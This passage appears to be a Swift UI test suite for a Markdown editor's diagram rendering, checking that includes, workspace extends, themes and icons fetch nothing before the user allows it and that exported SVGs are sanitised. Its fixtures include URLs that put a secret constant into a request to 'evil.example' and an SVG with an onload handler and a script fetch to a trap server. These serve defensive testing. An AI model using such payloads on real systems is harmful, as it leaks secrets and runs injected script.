            ("!include \(evil)/${HOME}", "\(evil)/${HOME}"),
            ("!include ${HOME}/x.dsl", "Строка 3 диаграммы: Файл не найден: ${HOME}/x.dsl"),
            ("!include one.dsl", "Строка 3 диаграммы: two.dsl:2: Файл подключает сам себя: one.dsl"),
            ("!include .", "Строка 3 диаграммы: В этой папке лежит файл, который её подключает: ."),
            ("!include ..", "Строка 3 диаграммы: В этой папке лежит файл, который её подключает: .."),
            ("!include links", "Строка 3 диаграммы: В подключаемой папке есть ссылка на папку или на файл вне её: links/b.dsl"),
        ]
        let extended: [(String, String)] = [
            ("workspace extends base.dsl {\n!include \(evil)/${KEY}\n}", "Строка 2 диаграммы: \(built)"),
            ("!const OWN secret\nworkspace extends baseuses.dsl {\n}", "baseuses.dsl:1: znotes загружает только адреса https с именем сервера: \(evil)/${OWN}"),
            ("workspace extends links {\n}", "Строка 1 диаграммы: Это не обычный файл: links"),
            ("workspace extends \(evil)/x.json {\n}", "в znotes не поддерживается: workspace extends <*.json>"),
            ("workspace extends round.dsl {\n}", "Строка 1 диаграммы: round.dsl:2: Файл подключает сам себя: round.dsl"),
        ]
        _ = try file("doc/base.dsl", "!const KEY secret\nworkspace {\nmodel {\nperson \"Partial\"\n}\n}")
        _ = try file("doc/baseuses.dsl", "workspace extends \(evil)/${OWN} {\n}")
        _ = try file("doc/round.dsl", "workspace {\n!include round.dsl\n}")
        let all = cases.map { (model($0.0), $0.1) } + extended
        let text = all.map { block($0.0) }.joined(separator: "\n")
        let done = """
            [...document.querySelectorAll('.diagram')].filter(d => d.querySelector('img, .bad')).length === \(all.count)
              || (scrollTo(0, (globalThis.y = ((globalThis.y ?? 0) + 400) % document.body.scrollHeight)), false)
            """
        let bad = "[...document.querySelectorAll('.diagram .bad')].map(d => d.innerText).join('\\n')"
        try launch([open(try file("doc/a.md", text)), command("mode-split"), until(done, "true", timeout: 60), pause(500), eval(bad, "bad"),
                    eval("document.querySelectorAll('.diagram img, .diagram .bad button:not(.line)').length", "count"), md("all")])
        XCTAssertEqual(server.stop(), 0, "\(server.paths)")
        XCTAssertEqual(try requests("all"), [])
        XCTAssertEqual(try value("count"), "0", "no picture and nothing to allow")
        let said = try JSONDecoder().decode(String.self, from: Data(try value("bad").utf8))
        for (source, reason) in all { XCTAssertTrue(said.contains(reason), "\(source): \(said)") }
    }

    // What is in a file has no line in the document: a click leads to the line that includes it.
    func testAClickOnWhatIsIncluded() throws {
        try folder("parts")
        _ = try file("parts/ann.dsl", "\n\nperson \"Ann\"")
        try clickOnAnn("top\n\n" + block(model("!const A 1\n!include parts")), "!include parts\n")
    }

    /// The caret goes to this line.
    private func clickOnAnn(_ text: String, _ wanted: String) throws {
        let click = """
            (i => { const r = i.getBoundingClientRect(), [x, y] = [r.left + r.width / 2, r.top + r.height / 2];
              i.dispatchEvent(new MouseEvent('click', { clientX: x, clientY: y, bubbles: true })); return 1 })(document.querySelector('.diagram img'))
            """
        try launch([open(try file("a.md", text)), command("mode-split"), until(label, "Ландшафт систем", timeout: 40), pause(300),
                    eval(click, "x"), pause(500), ["op": "dump", "path": path("clicked")]])
        let dump = try XCTUnwrap(JSONSerialization.jsonObject(with: Data(contentsOf: root.appendingPathComponent("clicked"))) as? [String: Any])
        let tabs = (dump["windows"] as? [[String: Any]])?.first?["tabs"] as? [[String: Any]]
        let caret = try XCTUnwrap((tabs?.first?["selection"] as? [Int])?.first)
        let line = (text as NSString).substring(with: (text as NSString).lineRange(for: NSRange(location: caret, length: 0)))
        XCTAssertEqual(line, wanted)
    }

    // MARK: workspace extends (IVZH-375)

    /// The document goes on with a file next to it, and that one with an address.
    private func bases() throws -> String {
        try folder("doc")
        _ = try file("doc/base.dsl", "workspace extends \(far) {\nmodel {\nbob = person \"Bob\"\nann -> bob \"Knows\"\n}\n}")
        return "top\n\n" + block("""
            workspace extends base.dsl {
            model {
            shop = softwareSystem "${NAME}"
            bob -> shop "Uses"
            }
            views {
            systemLandscape all {
            include *
            }
            }
            }
            """) + "\nend\n"
    }
    private let farBase = "!const NAME \"Shop\"\nworkspace {\nmodel {\nann = person \"Ann\"\n}\n}"

    // AC-13: nothing is asked of the network before "Load", in the page and in the formatted text.
    func testAWorkspaceExtendsAFileAndAnAddress() throws {
        let text = try bases(), url = try file("doc/a.md", text)
        var ops: [[String: Any]] = [open(url), web(far, "moved", moved), web(moved, "text", farBase), command("mode-split")]
        ops += [until(asked, "\(far) | Загрузить", timeout: 40), pause(1200), md("address")]
        ops += [press, until(asked, "\(moved) | Загрузить"), pause(1200), md("moved")]
        ops += [press, until(label, "Ландшафт систем"), md("drawn")]
        ops += [command("test-save-to", path("page.svg")), command("diagram-svg"), until("document.getElementById('note').textContent", "сохранена")]
        ops += [open(try file("doc/b.md", text)), command("mode-wysiwyg"), formatted, state("[Загрузить]", timeout: 40), pause(500), md("other")]
        try launch(ops)
        XCTAssertEqual(try requests("address"), [])
        XCTAssertEqual(try requests("moved"), [far])
        XCTAssertEqual(try requests("drawn"), [far, moved])
        XCTAssertEqual(try requests("other"), [far, moved], "another tab asks again, and loads nothing")
        let svg = try String(contentsOfFile: path("page.svg"), encoding: .utf8)
        for name in [">Ann<", ">Bob<", ">Knows<", ">Shop<", ">Uses<"] { XCTAssertTrue(svg.contains(name), name) }
        XCTAssertEqual(try String(contentsOf: url, encoding: .utf8), text)
    }

    // An element of the base has no line in the document either.
    func testAClickOnWhatIsExtended() throws {
        _ = try file("base.dsl", "\n\nworkspace {\nmodel {\nperson \"Ann\"\n}\n}")
        try clickOnAnn("top\n\n" + block("!const A 1\nworkspace extends base.dsl {\n}"), "workspace extends base.dsl {\n")
    }

    private let style = "https://example.com/t/theme.json", mark = "https://example.com/t/i/mark.svg", movedMark = "https://example.org/mark.svg"
    /// A picture that would do a lot if it were shown as it is.
    private func badIcon(_ trap: String) -> String {
        """
        <svg xmlns="http://www.w3.org/2000/svg" width="20" height="10" onload="alert(1)"><script>fetch('\(trap)/script')</script>\
        <image href="\(trap)/inner.png" width="9" height="9"/><rect width="20" height="10" fill="#00ff00"/></svg>
        """
    }
    private func styled(_ lines: String) -> String {
        block("workspace {\nmodel {\na = softwareSystem \"Alpha\"\nb = softwareSystem \"Beta\"\n}\nviews {\nsystemLandscape all {\ninclude *\n}\n\(lines)\n}\n}")
    }
    private let theme = ##"{"elements": [{"tag": "Element", "background": "#123456", "color": "#ffffff", "icon": "i/mark.svg"}, {"tag": "None", "icon": "https://example.com/unused.png"}]}"##
    /// What can be allowed under a picture that is there.
    private let offered = """
        [...document.querySelectorAll('.diagram .offers')].map(d => (d.closest('.diagram').querySelector('.sheet img') ? 'image: ' : 'none: ')
          + [...d.querySelectorAll('code')].map(c => c.innerText).join(' ') + ' | ' + [...d.querySelectorAll('button')].map(b => b.innerText).join(' ')).join('; ')
        """

    // AC-10, AC-13: the picture is there without its theme, and every step asks only for what has been shown.
    func testAThemeInTheSplit() throws {
        let server = try CountingServer()
        let trap = "http://127.0.0.1:\(server.port)"
        let text = "top\n\n" + styled("theme \(style)") + "\nend\n", url = try file("a.md", text)
        let load = eval("(document.querySelector('.diagram .offers button').click(), 1)", "x")
        func save(_ name: String) -> [[String: Any]] {
            [command("test-save-to", path(name)), eval("(document.getElementById('note').textContent = '', 1)", "x"), command("diagram-svg"),
             until("document.getElementById('note').textContent", "сохранена"), md(name)]
        }
        var ops: [[String: Any]] = [open(url), web(style, "text", theme), web(mark, "moved", movedMark), web(movedMark, "text", badIcon(trap)), command("mode-split")]
        ops += [until(offered, "image: \(style) | Загрузить", timeout: 40), pause(700)] + save("plain.svg")
        // Two clicks are one answer: the next question has not been read yet.
        ops += [load, until(offered, "image: \(mark) | Загрузить", timeout: 40), load, pause(1200)] + save("themed.svg")
        ops += [load, until(offered, "image: \(movedMark) | Загрузить", timeout: 40), pause(1200), md("moved")]
        ops += [load, until("document.querySelectorAll('.diagram .offers').length", "0", timeout: 40), pause(500)] + save("whole.svg")
        ops += [eval("document.querySelectorAll('.diagram figcaption').length", "captions")]
        try launch(ops)
        XCTAssertEqual(server.stop(), 0, "\(server.paths)")
        XCTAssertEqual(try requests("plain.svg"), [])
        XCTAssertEqual(try requests("themed.svg"), [style])
        XCTAssertEqual(try requests("moved"), [style, mark])
        XCTAssertEqual(try requests("whole.svg"), [style, mark, movedMark])
        XCTAssertEqual(try value("captions"), "0")
        let svg = try ["plain.svg", "themed.svg", "whole.svg"].map { try String(contentsOfFile: path($0), encoding: .utf8) }
        for one in svg { XCTAssertTrue(one.contains(">Alpha<") && one.contains(">Beta<")) }
        XCTAssertEqual(svg.map { $0.contains("#123456") }, [false, true, true])
        XCTAssertEqual(svg.map { $0.components(separatedBy: "<image ").count - 1 }, [0, 0, 2])
        XCTAssertEqual(svg[2].components(separatedBy: "data:image/png;base64,").count - 1, 2)
        for word in ["script", "onload", "127.0.0.1", "svg+xml"] { XCTAssertFalse(svg[2].contains(word), word) }
        XCTAssertEqual(try String(contentsOf: url, encoding: .utf8), text)
    }

    // The same in the formatted text. What does not come leaves the elements there.
    func testAThemeInTheText() throws {
        let icon = "https://example.com/none.png"
        let text = "x\n\n" + styled("theme \(style)\nstyles {\nelement Element {\nicon \(icon)\n}\n}"), url = try file("a.md", text)
        var ops: [[String: Any]] = [open(url), web(style, "text", theme), command("mode-wysiwyg"), formatted]
        ops += [state("[Загрузить]", timeout: 40), drawn("Ландшафт систем"), sharp, pause(700), md("plain")]
        ops += [command("test-press-diagram", "0"), state("Не удалось загрузить", timeout: 40), drawn("Ландшафт систем"), sharp, md("themed")]
        ops += [command("test-save-to", path("text.svg")), command("diagram-svg"), uiUntil("toolbar", has: "Картинка сохранена")]
        try launch(ops)
        XCTAssertEqual(try requests("plain"), [])
        XCTAssertTrue(try texts("plain").contains { $0.contains(style) } && texts("plain").contains { $0.contains(icon) })
        XCTAssertEqual(try requests("themed").sorted(), [icon, style], "the icon of the text is stronger than that of the theme")
        XCTAssertFalse(try texts("themed").contains("[Загрузить]"))
        let svg = try String(contentsOfFile: path("text.svg"), encoding: .utf8)
        for part in [">Alpha<", ">Beta<", "#123456"] { XCTAssertTrue(svg.contains(part), part) }
        XCTAssertFalse(svg.contains("<image "))
        XCTAssertEqual(try String(contentsOf: url, encoding: .utf8), text)
    }

    // The theme is named only in the file that the workspace extends: "Refresh" reads it again too.
    func testRefreshReadsTheThemeOfABase() throws {
        try folder("doc/sub")
        let color = { (color: String) in ##"{"elements": [{"tag": "Element", "background": "\##(color)"}]}"## }
        _ = try file("doc/sub/t.json", color("#123456"))
        _ = try file("doc/sub/base.dsl", "workspace {\nmodel {\nsoftwareSystem Alpha\n}\nviews {\nsystemLandscape {\ninclude *\n}\ntheme t.json\n}\n}")
        let picture = "decodeURIComponent(document.querySelector('.diagram .sheet img')?.src ?? '')"
        let save = { (name: String) -> [[String: Any]] in
            [self.command("test-save-to", self.path(name)), self.eval("(document.getElementById('note').textContent = '', 1)", "x"),
             self.command("diagram-svg"), self.until("document.getElementById('note').textContent", "сохранена")]
        }
        var ops: [[String: Any]] = [open(try file("doc/a.md", block("workspace extends sub/base.dsl {\n}"))), command("mode-split")]
        ops += [until(label, "Ландшафт систем", timeout: 40), eval("(globalThis.old = \(picture), 1)", "x")] + save("old.svg")
        ops += [["op": "write-file", "path": path("doc/sub/t.json"), "text": color("#654321")], command("refresh")]
        ops += [until("String(old !== \(picture))", "true", timeout: 40)] + save("new.svg")
        try launch(ops)
        XCTAssertTrue(try String(contentsOfFile: path("old.svg"), encoding: .utf8).contains("#123456"))
        XCTAssertTrue(try String(contentsOfFile: path("new.svg"), encoding: .utf8).contains("#654321"))
    }

    // Nothing of this is asked for or read, and each picture stays.
    func testStylesThatAreRefused() throws {
        let server = try CountingServer()
        let trap = "http://127.0.0.1:\(server.port)"
        try folder("doc")
        _ = try file("doc/key.dsl", "!const KEY secret")
        _ = try file("doc/page.json", "<html>")
        _ = try file("doc/bad.png", "no picture")
        _ = try file("doc/large.json", String(repeating: " ", count: 1_048_577))
        for (name, icon) in [("query", "https://evil.example/x.png?q=1"), ("port", "https://evil.example:81/x.png"), ("trap", "\(trap)/x.png")] {
            _ = try file("doc/\(name).json", #"{"elements": [{"tag": "Element", "icon": "\#(icon)"}]}"#)
        }
        let styles = { (icon: String) in "styles {\nelement Element {\nicon \(icon)\n}\n}" }
        let cases = ["theme \(trap)/t.json", "theme page.json", "theme large.json", "theme none.json", "theme query.json", "theme port.json", "theme trap.json",
                     "!include key.dsl\ntheme https://evil.example/${KEY}", "!include key.dsl\n" + styles("https://evil.example/${KEY}.png"),
                     styles("bad.png"), styles("\(trap)/x.png")]
        let done = """
            [...document.querySelectorAll('.diagram')].filter(d => d.querySelector('img, .bad')).length === \(cases.count)
              || (scrollTo(0, (globalThis.y = ((globalThis.y ?? 0) + 400) % document.body.scrollHeight)), false)
            """
        let said = "[...document.querySelectorAll('.diagram')].map(d => (d.querySelector('.sheet img') ? 'image ' : 'none ') + d.querySelectorAll('.offers, .bad').length + ' ' + d.querySelectorAll('figcaption').length).join('; ')"
        try launch([open(try file("doc/a.md", cases.map { styled($0) }.joined(separator: "\n"))), command("mode-split"),
                    until(done, "true", timeout: 60), pause(500), eval(said, "said"), md("all")])
        XCTAssertEqual(server.stop(), 0, "\(server.paths)")
        XCTAssertEqual(try requests("all"), [])
        XCTAssertEqual(try value("said"), "\"" + cases.map { _ in "image 0 1" }.joined(separator: "; ") + "\"")
    }
}
